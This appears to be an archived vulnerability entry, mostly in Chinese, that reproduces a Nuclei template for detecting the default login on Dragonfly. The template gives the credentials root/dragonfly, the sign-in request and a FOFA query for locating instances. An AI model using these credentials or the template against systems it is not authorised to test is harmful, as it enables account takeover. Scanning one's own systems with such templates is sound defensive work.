---
title: 'dragonfly-default-login: Dragonfly - Default Login'
cve: ''
severity: 高危
type: ''
vendor: linuxfoundation
product: Dragonfly
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/dragonfly/dragonfly-default-login.yaml
biupoc_url: https://poc.biu.life/ti/Jl5pDrI2qNJrjXc8DlRb3wxMSleKuhVXi8ne1iPVr6yz0lFzuRLgiNr1OvN6X99nMmmU5CSOvyYjwW2gkQ
references:
- https://github.com/projectdiscovery/nuclei-templates
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.1
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/dragonfly/dragonfly-default-login.yaml
---

# dragonfly-default-login: Dragonfly - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Jl5pDrI2qNJrjXc8DlRb3wxMSleKuhVXi8ne1iPVr6yz0lFzuRLgiNr1OvN6X99nMmmU5CSOvyYjwW2gkQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Dragonfly
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Dragonfly was using the default username, and the password was discovered.

## PoC

```yaml
id: dragonfly-default-login

info:
  name: Dragonfly - Default Login
  author: DhiyaneshDK
  severity: high
  description: |
    Dragonfly was using the default username, and the password was discovered.
  metadata:
    verified: true
    max-request: 1
    fofa-query: body="logo-dragonfly.png"
  tags: dragonfly,default-login,vuln

variables:
  username: "root"
  password: "dragonfly"

http:
  - raw:
      - |
        POST /api/v1/users/signin HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json;charset=UTF-8

        {"name":"{{username}}","password":"{{password}}"}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"token":'
          - '{"expire":'
        condition: and

      - type: word
        part: content_type
        words:
          - "application/json"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100a66ff9b8904f998d97f181610a2954a5091630b2ce9ee3fee0f6fe296c33d07e022100d9e24d21f7e467523521339254c9a4e8da9671e550c4692fa53233fffa5a8d66:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dragonfly-default-login-dragonfly-default-login.yaml`](../../pocs/2025/2025_dragonfly-default-login-dragonfly-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.1
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/dragonfly/dragonfly-default-login.yaml
